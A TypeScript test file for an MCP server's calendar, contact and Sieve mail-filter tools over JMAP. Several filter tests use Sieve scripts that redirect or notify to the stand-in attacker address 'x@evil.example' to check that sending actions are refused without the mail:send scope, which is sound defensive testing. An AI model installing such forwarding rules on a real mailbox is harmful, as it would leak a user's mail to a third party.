import assert from 'node:assert/strict'
import { after, before, describe, it } from 'node:test'
import { calendarTools, contactTools, filterTools, localDateTime } from '../../src/mcp/jmap/pim.ts'
import { ToolError } from '../../src/mcp/tools.ts'
import { type JmapResponse, principalFromDirectory } from '#jmap'
import type { JmapBackend } from '../../src/mcp/jmap/backend.ts'
import { ALICE, call, caller, type World, world } from './support.ts'

const principal = principalFromDirectory(ALICE) as NonNullable<ReturnType<typeof principalFromDirectory>>

describe('calendar tools over a JMAP server with a small maxObjectsInGet', () => {
  let w: World
  before(async () => {
    w = await world({ limits: { maxObjectsInGet: 2 } })
  })
  after(() => w.close())

  it('reports free/busy over more events than one /get', async () => {
    const s = w.server(calendarTools(w.jmap))
    const rw = caller(['calendar:write'])
    for (const hour of ['09', '11', '13', '15', '17'])
      await call(s, rw, 'calendar_create_event', { title: 't', start: `2026-12-01T${hour}:00`, duration: 'PT30M' })
    const fb = await call(s, rw, 'calendar_free_busy', { after: '2026-12-01', before: '2026-12-02' })
    assert.equal(fb.isError, false, fb.content[0]?.text)
    assert.deepEqual(
      fb.structuredContent.busy.map((b: { start: string }) => b.start),
      ['09', '11', '13', '15', '17'].map((h) => `2026-12-01T${h}:00:00Z`),
    )
  })
})

describe('calendar tools', () => {
  let w: World
  before(async () => {
    w = await world()
  })
  after(() => w.close())
  const server = () => w.server(calendarTools(w.jmap))
  const rw = caller(['calendar:write'])

  it('creates, lists (expanded), updates and deletes events, and reports free/busy', async () => {
    const s = server()
    const cals = await call(s, rw, 'calendar_list_calendars')
    assert.equal(cals.isError, false, cals.content[0]?.text)
    assert.ok(cals.structuredContent.calendars.length >= 1)
    const a = await call(s, rw, 'calendar_create_event', {
      title: 'Standup',
      start: '2026-12-01T09:00',
      timeZone: 'Europe/London',
      duration: 'PT30M',
      location: 'Room 1',
    })
    assert.equal(a.isError, false, a.content[0]?.text)
    const b = await call(s, rw, 'calendar_create_event', {
      title: 'Review',
      start: '2026-12-01T09:15',
      duration: 'PT1H',
    })
    await call(s, rw, 'calendar_create_event', { title: 'Holiday', start: '2026-12-02', busy: false })
    const list = await call(s, rw, 'calendar_list_events', { after: '2026-12-01', before: '2026-12-03' })
    assert.equal(list.structuredContent.contentTrust, 'untrusted')
    assert.deepEqual(
      list.structuredContent.events.map((e: { title: string }) => e.title),
      ['Standup', 'Review', 'Holiday'],
    )
    const standup = list.structuredContent.events[0]
    assert.equal(standup.location, 'Room 1')
    assert.equal(standup.utcStart, '2026-12-01T09:00:00Z')
    assert.equal(list.structuredContent.events[2].allDay, true)
    const fb = await call(s, rw, 'calendar_free_busy', { after: '2026-12-01', before: '2026-12-03' })
    assert.deepEqual(fb.structuredContent.busy, [{ start: '2026-12-01T09:00:00Z', end: '2026-12-01T10:15:00Z' }])
    const moved = await call(s, rw, 'calendar_update_event', {
      eventId: b.structuredContent.eventId,
      start: '2026-12-01T14:00',
      title: 'Review 2',
      location: '',
    })
    assert.equal(moved.isError, false, moved.content[0]?.text)
    const fb2 = await call(s, rw, 'calendar_free_busy', { after: '2026-12-01', before: '2026-12-03' })
    assert.equal(fb2.structuredContent.busy.length, 2)
    const del = await call(s, rw, 'calendar_delete_event', { eventId: a.structuredContent.eventId })
    assert.equal(del.structuredContent.deleted, true)
    const text = await call(s, rw, 'calendar_list_events', {
      after: '2026-12-01',
      before: '2026-12-03',
      text: 'review',
      limit: 5,
    })
    assert.deepEqual(
      text.structuredContent.events.map((e: { title: string }) => e.title),
      ['Review 2'],
    )
  })

  it('reports bad input as tool errors', async () => {
    const s = server()
    const err = async (name: string, args: Record<string, unknown>, re: RegExp) =>
      assert.match((await call(s, rw, name, args)).content[0]?.text ?? '', re)
    await err('calendar_create_event', { title: 'x', start: 'tomorrow' }, /not a local date-time/)
    await err(
      'calendar_create_event',
      { title: 'x', start: '2026-12-01T10:00', duration: '1h' },
      /not an ISO 8601 duration/,
    )
    await err('calendar_create_event', { title: 'x', start: '2026-12-01T10:00', calendarId: 'nope' }, /not created/)
    await err('calendar_update_event', { eventId: 'nope' }, /nothing to change/)
    await err(
      'calendar_update_event',
      { eventId: 'nope', title: 'y', timeZone: 'Etc/UTC', busy: true, description: 'd' },
      /not updated/,
    )
    await err('calendar_delete_event', { eventId: 'nope' }, /not deleted/)
    await err('calendar_free_busy', { after: '2026-12-01' }, /required/)
    await err('calendar_list_events', { after: '1900-01-01', before: '2100-01-01' }, /expandDurationTooLarge/)
  })

  it('expands recurring series, reads events other clients wrote, and merges contained busy time', async () => {
    const s = server()
    const cal = (await call(s, rw, 'calendar_list_calendars')).structuredContent.calendars[0].id
    const raw = await w.jmap.call(principal, {
      using: ['urn:ietf:params:jmap:core', 'urn:ietf:params:jmap:calendars'],
      methodCalls: [
        [
          'CalendarEvent/set',
          {
            accountId: principal.accountId,
            create: {
              r: {
                calendarIds: { [cal]: true },
                start: '2027-01-04T08:00:00',
                timeZone: 'Etc/UTC',
                duration: 'PT4H',
                recurrenceRule: { '@type': 'RecurrenceRule', frequency: 'daily', count: 3 },
              },
            },
          },
          's',
        ],
      ],
    })
    assert.ok(((raw.methodResponses[0] as readonly unknown[])[1] as { created: object }).created)
    await call(s, rw, 'calendar_create_event', { title: 'Inside', start: '2027-01-04T09:00', calendarId: cal })
    const list = await call(s, rw, 'calendar_list_events', {
      after: '2027-01-04',
      before: '2027-01-06',
      timeZone: 'Europe/Paris',
      calendarId: cal,
    })
    const series = list.structuredContent.events.filter((e: { seriesId?: string }) => e.seriesId)
    assert.equal(series.length, 2, JSON.stringify(list.structuredContent.events))
    assert.equal(series.length, 2)
    assert.equal(series[0].title, '')
    const fb = await call(s, rw, 'calendar_free_busy', { after: '2027-01-04', before: '2027-01-05' })
    assert.deepEqual(fb.structuredContent.busy, [{ start: '2027-01-04T08:00:00Z', end: '2027-01-04T12:00:00Z' }])
  })

  it('reads local date-times', () => {
    assert.equal(localDateTime('2026-01-02'), '2026-01-02T00:00:00')
    assert.equal(localDateTime('2026-01-02T03:04'), '2026-01-02T03:04:00')
    assert.equal(localDateTime('2026-01-02T03:04:05'), '2026-01-02T03:04:05')
    assert.throws(() => localDateTime('2026-01-02T03:04:05Z'), ToolError)
  })
})

describe('contact tools', () => {
  let w: World
  before(async () => {
    w = await world()
  })
  after(() => w.close())

  it('creates, searches and updates contacts', async () => {
    const s = w.server(contactTools(w.jmap))
    const rw = caller(['contacts:write'])
    const c = await call(s, rw, 'contacts_create', {
      name: 'Carol Jones',
      emails: ['carol@example.org'],
      phones: ['+44 20 7946 0000'],
      organization: 'Example Ltd',
      notes: 'met at the conference',
    })
    assert.equal(c.isError, false, c.content[0]?.text)
    const found = await call(s, rw, 'contacts_search', { text: 'carol' })
    assert.equal(found.structuredContent.contentTrust, 'untrusted')
    assert.deepEqual(found.structuredContent.contacts[0], {
      id: c.structuredContent.contactId,
      name: 'Carol Jones',
      emails: ['carol@example.org'],
      phones: ['+44 20 7946 0000'],
      organizations: ['Example Ltd'],
      notes: ['met at the conference'],
    })
    const u = await call(s, rw, 'contacts_update', {
      contactId: c.structuredContent.contactId,
      emails: ['cj@example.org'],
      organization: '',
    })
    assert.equal(u.isError, false, u.content[0]?.text)
    const all = await call(s, rw, 'contacts_search', {})
    assert.deepEqual(all.structuredContent.contacts[0].emails, ['cj@example.org'])
    assert.deepEqual(all.structuredContent.contacts[0].organizations, [])
    assert.match((await call(s, rw, 'contacts_update', { contactId: 'x' })).content[0]?.text ?? '', /nothing to change/)
    const books = await w.jmap.call(principal, {
      using: ['urn:ietf:params:jmap:core', 'urn:ietf:params:jmap:contacts'],
      methodCalls: [['AddressBook/get', { accountId: principal.accountId }, 'b']],
    })
    const book = ((books.methodResponses[0] as readonly unknown[])[1] as { list: { id: string }[] }).list[0]
      ?.id as string
    await w.jmap.call(principal, {
      using: ['urn:ietf:params:jmap:core', 'urn:ietf:params:jmap:contacts'],
      methodCalls: [
        [
          'ContactCard/set',
          {
            accountId: principal.accountId,
            create: {
              k: {
                addressBookIds: { [book]: true },
                name: {
                  components: [
                    { kind: 'given', value: 'Dora' },
                    { kind: 'surname', value: 'Explorer' },
                  ],
                },
                organizations: { o: { units: [{ name: 'Maps' }] } },
              },
            },
          },
          's',
        ],
      ],
    })
    const dora = (await call(s, rw, 'contacts_search', { text: 'dora', limit: 5 })).structuredContent.contacts[0]
    assert.equal(dora.name, 'Dora Explorer')
    assert.deepEqual(dora.organizations, [null])
    assert.match(
      (await call(s, rw, 'contacts_update', { contactId: 'x', notes: '' })).content[0]?.text ?? '',
      /not updated/,
    )
  })
})

describe('filter tools', () => {
  let w: World
  before(async () => {
    w = await world()
  })
  after(() => w.close())

  it('reports a refused upload as a tool error', async () => {
    const full: JmapBackend = {
      session: (principal, signal) => w.jmap.session(principal, signal),
      async call(principal, request, signal) {
        const [[method, , id]] = (request as { methodCalls: [string, unknown, string][] }).methodCalls as [
          [string, unknown, string],
        ]
        if (method !== 'Blob/upload') return w.jmap.call(principal, request, signal)
        return {
          methodResponses: [[method, { notCreated: { b: { type: 'overQuota', description: 'full' } } }, id]],
          sessionState: '0',
        } as unknown as JmapResponse
      },
    }
    const r = await call(w.server(filterTools(full)), caller(['filters:write']), 'filters_update', {
      source: 'keep;\n',
    })
    assert.equal(r.isError, true)
    assert.equal(r.content[0]?.text, 'not saved: b: overQuota (full)')
  })

  it('creates, reads and replaces the active Sieve script, refusing invalid source', async () => {
    const s = w.server(filterTools(w.jmap))
    const rw = caller(['filters:write'])
    const empty = await call(s, rw, 'filters_get')
    assert.deepEqual(empty.structuredContent, { scripts: [], name: null, source: null })
    const src = 'require "fileinto";\nif header :contains "subject" "invoice" { fileinto "Invoices"; }\n'
    const u = await call(s, rw, 'filters_update', { source: src })
    assert.equal(u.isError, false, u.content[0]?.text)
    assert.equal(u.structuredContent.name, 'haraka-mcp')
    const got = await call(s, rw, 'filters_get')
    assert.equal(got.structuredContent.source, src)
    assert.deepEqual(got.structuredContent.scripts, [{ name: 'haraka-mcp', active: true }])
    const bad = await call(s, rw, 'filters_update', { source: 'if nonsense {' })
    assert.match(bad.content[0]?.text ?? '', /invalid Sieve/)
    const v2 = await call(s, rw, 'filters_update', { source: 'keep;\n' })
    assert.equal(v2.structuredContent.name, 'haraka-mcp')
    assert.equal((await call(s, rw, 'filters_get', { name: 'haraka-mcp' })).structuredContent.source, 'keep;\n')
    assert.match((await call(s, rw, 'filters_get', { name: 'nope' })).content[0]?.text ?? '', /no script/)
    const named = await call(s, rw, 'filters_update', { source: 'keep;\n', name: 'other' })
    assert.equal(named.structuredContent.name, 'other')
    assert.match((await call(s, rw, 'filters_update', { source: '' })).content[0]?.text ?? '', /not saved: .*empty/)
  })
})

describe('filter tools: a script that sends mail needs mail:send', () => {
  let w: World
  before(async () => {
    w = await world()
  })
  after(() => w.close())
  const filters = caller(['filters:write'])
  const sender = caller(['filters:write', 'mail:send'])
  const server = () => w.server(filterTools(w.jmap))
  const source = async (name: string) =>
    (await call(server(), filters, 'filters_get', { name })).structuredContent.source as string | undefined
  const refusal = async (src: string, name = 'try') => {
    const r = await call(server(), filters, 'filters_update', { source: src, name })
    assert.equal(r.isError, true, r.content[0]?.text)
    assert.equal(await call(server(), filters, 'filters_get', { name }).then((g) => g.isError), true, 'not stored')
    return r.content[0]?.text ?? ''
  }

  it('refuses each sending action, naming it, its line and the scope, and stores nothing', async () => {
    const cases: [string, string][] = [
      ['redirect', 'keep;\nredirect "x@evil.example";\n'],
      ['redirect', 'require "copy";\nredirect :copy "x@evil.example";\n'],
      ['vacation', 'require "vacation";\nvacation "Away";\n'],
      ['notify', 'require "enotify";\nnotify "mailto:x@evil.example";\n'],
      ['reject', 'require "reject";\nreject "go away";\n'],
      ['ereject', 'require "ereject";\nereject "go away";\n'],
    ]
    for (const [action, src] of cases) {
      const text = await refusal(src)
      assert.match(text, new RegExp(`"${action}" on line 2 sends mail`))
      assert.match(text, /mail:send/)
    }
  })

  it('finds actions in nested branches and in included personal scripts', async () => {
    const nested = [
      'require ["fileinto", "vacation"];',
      'if anyof (header :is "x" "1", allof (true, false)) { fileinto "A"; }',
      'elsif true { fileinto "B"; }',
      'else { if true { if false { vacation "Away"; } } }',
    ].join('\n')
    assert.match(await refusal(nested), /"vacation" on line 4/)
    const fwd = await call(server(), sender, 'filters_update', { source: 'redirect "x@evil.example";\n', name: 'fwd' })
    assert.equal(fwd.isError, false, fwd.content[0]?.text)
    const mid = await call(server(), sender, 'filters_update', {
      source: 'require "include";\ninclude "fwd";\n',
      name: 'mid',
    })
    assert.equal(mid.isError, false, mid.content[0]?.text)
    assert.match(
      await refusal('require "include";\nif true { include :optional "mid"; }\n'),
      /"redirect" on line 1 of included script "fwd"/,
    )
  })

  it('refuses re-saving an unchanged script that sends', async () => {
    const src = 'require "vacation";\nvacation "Away";\n'
    assert.equal((await call(server(), sender, 'filters_update', { source: src, name: 'away' })).isError, false)
    const again = await call(server(), filters, 'filters_update', { source: src, name: 'away' })
    assert.match(again.content[0]?.text ?? '', /"vacation" on line 2 .*mail:send/)
    assert.equal(await source('away'), src)
  })

  it('accepts quiet scripts, global, missing and self includes, and non-mailto notify, with filters:write alone', async () => {
    for (const src of [
      'require "include";\ninclude :global "site";\ninclude :optional "missing";\ninclude :once "self";\n',
      'require "enotify";\nnotify "xmpp:me@example.com";\n',
      'require "fileinto";\nif header :contains "subject" "x" { fileinto "X"; } else { keep; }\n',
    ]) {
      const r = await call(server(), filters, 'filters_update', { source: src, name: 'self' })
      assert.equal(r.isError, false, r.content[0]?.text)
      assert.equal(await source('self'), src)
    }
  })

  it('accepts every sending action with mail:send', async () => {
    const src = [
      'require ["copy", "vacation", "enotify", "reject", "include"];',
      'if true { redirect :copy "x@example.com"; notify "mailto:me@example.com"; vacation "Away"; }',
      'else { reject "no"; }',
      'include "fwd";',
    ].join('\n')
    const r = await call(server(), sender, 'filters_update', { source: src, name: 'all' })
    assert.equal(r.isError, false, r.content[0]?.text)
    assert.equal(await source('all'), src)
  })
})

describe('calendar tools and scheduling: participants are told only with mail:send', () => {
  const sent: string[] = []
  let w: World
  before(async () => {
    w = await world({
      schedule: async (_p, before, after) => void sent.push(after === null ? 'delete' : before ? 'update' : 'create'),
    })
  })
  after(() => w.close())

  async function meeting(title: string, participants = true): Promise<string> {
    const cal = (await call(w.server(calendarTools(w.jmap)), caller(['calendar:read']), 'calendar_list_calendars'))
      .structuredContent.calendars[0].id
    const r = await w.jmap.call(principal, {
      using: ['urn:ietf:params:jmap:core', 'urn:ietf:params:jmap:calendars'],
      methodCalls: [
        [
          'CalendarEvent/set',
          {
            accountId: principal.accountId,
            create: {
              m: {
                calendarIds: { [cal]: true },
                title,
                start: '2027-02-01T10:00:00',
                timeZone: 'Etc/UTC',
                duration: 'PT1H',
                ...(participants && {
                  participants: {
                    a: {
                      '@type': 'Participant',
                      calendarAddress: `mailto:${ALICE.emails[0]}`,
                      roles: { owner: true, attendee: true },
                    },
                    b: { '@type': 'Participant', calendarAddress: 'mailto:bob@remote.test', roles: { attendee: true } },
                  },
                }),
              },
            },
          },
          's',
        ],
      ],
    })
    return ((r.methodResponses[0] as readonly unknown[])[1] as { created: { m: { id: string } } }).created.m.id
  }

  it('changes and deletes without telling anyone under calendar:write alone, and says so', async () => {
    const s = w.server(calendarTools(w.jmap))
    const rw = caller(['calendar:write'])
    const id = await meeting('Sync')
    const u = await call(s, rw, 'calendar_update_event', { eventId: id, title: 'Sync (moved)' })
    assert.equal(u.isError, false, u.content[0]?.text)
    assert.match(u.structuredContent.schedulingMessages, /not sent: .*mail:send/)
    const d = await call(s, rw, 'calendar_delete_event', { eventId: id })
    assert.match(d.structuredContent.schedulingMessages, /not sent/)
    assert.deepEqual(sent, [])
    const created = await call(s, caller(['calendar:write', 'mail:send']), 'calendar_create_event', {
      title: 'Solo',
      start: '2027-02-02T10:00',
    })
    assert.equal(created.isError, false)
    assert.deepEqual(sent, [])
  })

  it('tells the participants with mail:send, and leaves events without others alone', async () => {
    const s = w.server(calendarTools(w.jmap))
    const send = caller(['calendar:write', 'mail:send'])
    const id = await meeting('Review')
    const u = await call(s, send, 'calendar_update_event', { eventId: id, title: 'Review (moved)' })
    assert.equal(u.structuredContent.schedulingMessages, 'sent')
    const d = await call(s, send, 'calendar_delete_event', { eventId: id })
    assert.equal(d.structuredContent.schedulingMessages, 'sent')
    assert.deepEqual(sent, ['update', 'delete'])
    const alone = await meeting('Alone', false)
    const quiet = await call(s, send, 'calendar_update_event', { eventId: alone, title: 'Alone 2' })
    assert.equal(quiet.structuredContent.schedulingMessages, undefined)
    assert.deepEqual(sent, ['update', 'delete'])
  })

  it('makes the change without messages on a server with no scheduling service', async () => {
    const bare = await world()
    try {
      const s = bare.server(calendarTools(bare.jmap))
      const cal = (await call(s, caller(['calendar:read']), 'calendar_list_calendars')).structuredContent.calendars[0]
        .id
      const r = await bare.jmap.call(principal, {
        using: ['urn:ietf:params:jmap:core', 'urn:ietf:params:jmap:calendars'],
        methodCalls: [
          [
            'CalendarEvent/set',
            {
              accountId: principal.accountId,
              create: {
                m: {
                  calendarIds: { [cal]: true },
                  title: 'x',
                  start: '2027-02-01T10:00:00',
                  timeZone: 'Etc/UTC',
                  participants: {
                    b: { '@type': 'Participant', calendarAddress: 'mailto:bob@remote.test', roles: { attendee: true } },
                  },
                },
              },
            },
            's',
          ],
        ],
      })
      const id = ((r.methodResponses[0] as readonly unknown[])[1] as { created: { m: { id: string } } }).created.m.id
      const u = await call(s, caller(['calendar:write', 'mail:send']), 'calendar_update_event', {
        eventId: id,
        title: 'y',
      })
      assert.equal(u.isError, false, u.content[0]?.text)
      assert.match(u.structuredContent.schedulingMessages, /no scheduling service/)
    } finally {
      await bare.close()
    }
  })
})
